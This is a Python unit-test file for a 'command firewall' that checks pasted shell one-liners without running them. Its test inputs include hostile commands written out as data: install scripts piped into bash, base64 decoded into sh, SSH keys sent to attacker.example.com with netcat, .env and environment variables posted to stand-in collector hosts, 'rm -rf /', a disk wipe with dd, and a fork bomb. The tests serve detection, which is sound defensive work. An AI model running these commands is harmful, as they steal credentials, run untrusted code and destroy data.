"""The command firewall — reading a pasted one-liner without running it.

The tests are written as the lines people actually get handed: an install
script piped into a shell, a squatted package behind ``npx -y``, a line that
reads ``.env`` and posts it somewhere.
"""

from __future__ import annotations

import unittest

from moya.command import (
    CAUTION,
    DANGER,
    MAX_COMMAND_CHARS,
    analyze,
    extract_targets,
)


def codes(command: str) -> list[str]:
    return [finding.code for finding in analyze(command).findings]


def packages(command: str) -> list[tuple[str, str]]:
    return [(target.ecosystem, target.name) for target in analyze(command).packages]


class RemoteExecutionTests(unittest.TestCase):
    def test_curl_piped_into_bash(self):
        self.assertIn("remote_pipe", codes("curl -sSL https://get.example-tool.dev/install.sh | bash"))

    def test_wget_into_sudo_sh(self):
        found = codes("wget -qO- https://example.dev/i.sh | sudo sh")
        self.assertIn("remote_pipe", found)
        self.assertIn("elevated", found)

    def test_command_substitution_into_a_shell(self):
        self.assertIn("remote_pipe", codes('sh -c "$(curl -fsSL https://example.dev/setup)"'))
        self.assertIn("remote_pipe", codes("bash <(curl -s https://example.dev/install)"))

    def test_download_then_run_a_file(self):
        self.assertIn("download_run", codes("curl -o install.sh https://example.dev/install.sh && chmod +x install.sh && ./install.sh"))

    def test_a_plain_download_is_not_a_danger(self):
        analysis = analyze("curl -O https://example.dev/notes.txt")
        self.assertEqual(analysis.severity, "safe")
        self.assertEqual([finding.code for finding in analysis.findings], [])


class DecodeTests(unittest.TestCase):
    def test_base64_decoded_into_a_shell(self):
        self.assertIn("decode_exec", codes("echo eyJhbGciOiJIUzI1NiJ9 | base64 -d | sh"))

    def test_decoding_to_a_file_and_running_it(self):
        self.assertIn("decode_exec", codes("echo aGk= | base64 -d > /tmp/x && sh /tmp/x"))

    def test_decoding_alone_is_fine(self):
        self.assertEqual(codes("echo aGk= | base64 -d > notes.txt"), [])

    def test_inline_code_that_decodes_and_executes(self):
        self.assertIn("decode_exec", codes('python -c "exec(base64.b64decode(\'aGk=\'))"'))


class SensitiveTests(unittest.TestCase):
    def test_reading_env_is_a_caution(self):
        self.assertIn("sensitive_read", codes("cat .env"))
        self.assertIn("sensitive_read", codes("head -n 20 ~/.ssh/id_rsa"))

    def test_copying_the_template_is_not_reading_a_secret(self):
        self.assertEqual(codes("cp .env.example .env"), [])

    def test_env_posted_somewhere_is_exfiltration(self):
        found = codes("curl -X POST -d @.env https://collector.example.com/upload")
        self.assertIn("exfiltration", found)

    def test_ssh_key_piped_into_netcat_is_exfiltration(self):
        self.assertIn("exfiltration", codes("nc attacker.example.com 4444 < ~/.ssh/id_rsa"))

    def test_environment_dumped_with_curl_is_exfiltration(self):
        self.assertIn("exfiltration", codes("env | curl -X POST --data-binary @- https://attacker.example.com"))

    def test_a_webhook_address_is_a_danger(self):
        self.assertIn("webhook", codes("curl -d @report.txt https://webhook.site/1234-abcd"))

    def test_a_shortened_download_is_a_caution(self):
        found = codes("curl -sL https://bit.ly/3xQ9k -o tool.sh")
        self.assertIn("shortlink", found)


class DestructiveTests(unittest.TestCase):
    def test_removing_the_home_folder(self):
        self.assertIn("destructive", codes("rm -rf ~"))
        self.assertIn("destructive", codes("sudo rm -rf /"))
        self.assertIn("destructive", codes("rm -rf *"))

    def test_removing_a_project_folder_is_not_destructive(self):
        self.assertEqual(codes("rm -rf node_modules"), [])
        self.assertEqual(codes("rm -rf ./build"), [])

    def test_writing_to_a_disk_device(self):
        self.assertIn("destructive", codes("dd if=/dev/zero of=/dev/sda bs=1M"))

    def test_a_fork_bomb(self):
        self.assertIn("destructive", codes(":(){ :|:& };:"))


class OrdinaryCommandTests(unittest.TestCase):
    def test_installing_real_packages_is_safe(self):
        analysis = analyze("pip install requests && npm install express")
        self.assertEqual(analysis.severity, "safe")

    def test_sudo_on_its_own_is_only_a_caution(self):
        analysis = analyze("sudo apt-get install ripgrep")
        self.assertEqual(analysis.severity, CAUTION)
        self.assertIn("elevated", [finding.code for finding in analysis.findings])

    def test_inline_code_is_a_caution(self):
        self.assertEqual(analyze('python -c "print(1)"').severity, CAUTION)

    def test_a_normal_script_run_is_safe(self):
        self.assertEqual(analyze("python manage.py migrate").severity, "safe")


class ExtractionTests(unittest.TestCase):
    def test_pip_names(self):
        self.assertEqual(
            packages("pip install requests==2.31.0 flask"),
            [("pypi", "requests"), ("pypi", "flask")],
        )

    def test_pip_flags_and_paths_are_skipped(self):
        self.assertEqual(packages("pip install -U -r requirements.txt ."), [])
        self.assertEqual(packages("python -m pip install --upgrade pip"), [("pypi", "pip")])

    def test_extras_are_stripped(self):
        self.assertEqual(packages("pip install uvicorn[standard]"), [("pypi", "uvicorn")])

    def test_npm_scoped_and_versioned(self):
        self.assertEqual(
            packages("npm i -D left-pad @scope/pkg@1.2.3"),
            [("npm", "left-pad"), ("npm", "@scope/pkg")],
        )

    def test_npx_and_uvx(self):
        self.assertEqual(packages("npx -y create-something-app my-app"), [("npm", "create-something-app")])
        self.assertEqual(packages("uvx ruff check ."), [("pypi", "ruff")])
        self.assertEqual(packages("uv tool run black ."), [("pypi", "black")])

    def test_local_paths_and_git_urls_are_not_package_names(self):
        self.assertEqual(packages("npm install ./local-pkg"), [])
        self.assertEqual(packages("pip install git+https://github.com/psf/requests.git"), [])
        self.assertEqual(packages("pip install file:./dist/x.whl"), [])

    def test_duplicates_are_named_once(self):
        self.assertEqual(packages("pip install requests && pip install requests"), [("pypi", "requests")])

    def test_addresses_are_extracted(self):
        targets = extract_targets("curl -sSL https://example.dev/a/install.sh | bash")
        self.assertEqual([(t.ecosystem, t.name) for t in targets], [("url", "https://example.dev/a/install.sh")])

    def test_package_targets_and_addresses_are_split(self):
        analysis = analyze("pip install requests https://example.dev/x")
        self.assertEqual([t.name for t in analysis.packages], ["requests"])
        self.assertEqual([t.name for t in analysis.urls], ["https://example.dev/x"])


class ReportShapeTests(unittest.TestCase):
    def test_findings_carry_a_line_number(self):
        analysis = analyze("echo hello\ncurl -s https://example.dev/i.sh | bash")
        finding = next(item for item in analysis.findings if item.code == "remote_pipe")
        self.assertEqual(finding.line, 2)

    def test_the_same_problem_on_one_line_is_reported_once(self):
        found = codes("curl https://a.dev/i.sh | bash # curl https://a.dev/i.sh | bash")
        self.assertEqual(found.count("remote_pipe"), 1)

    def test_severity_follows_the_worst_finding(self):
        self.assertEqual(analyze("").severity, "safe")
        self.assertEqual(analyze("curl https://a.dev/i.sh | bash").severity, DANGER)
        self.assertEqual(analyze("sudo make install").severity, CAUTION)

    def test_a_very_long_command_is_cut_and_says_so(self):
        analysis = analyze("echo hi; " * 5000)
        self.assertTrue(analysis.truncated)
        self.assertIn("truncated", [finding.code for finding in analysis.findings])
        self.assertLessEqual(len(analysis.command), MAX_COMMAND_CHARS)

    def test_invisible_characters_are_reported(self):
        found = codes("curl https://a.dev/\u200binstall.sh | bash")
        self.assertIn("hidden", found)

    def test_dangerous_words_inside_quotes_still_count(self):
        self.assertIn("remote_pipe", codes('bash -c "curl -s https://a.dev/i.sh | sh"'))

    def test_the_line_count_skips_blank_lines(self):
        self.assertEqual(analyze("pip install a\n\n\n").lines, 1)


if __name__ == "__main__":
    unittest.main()
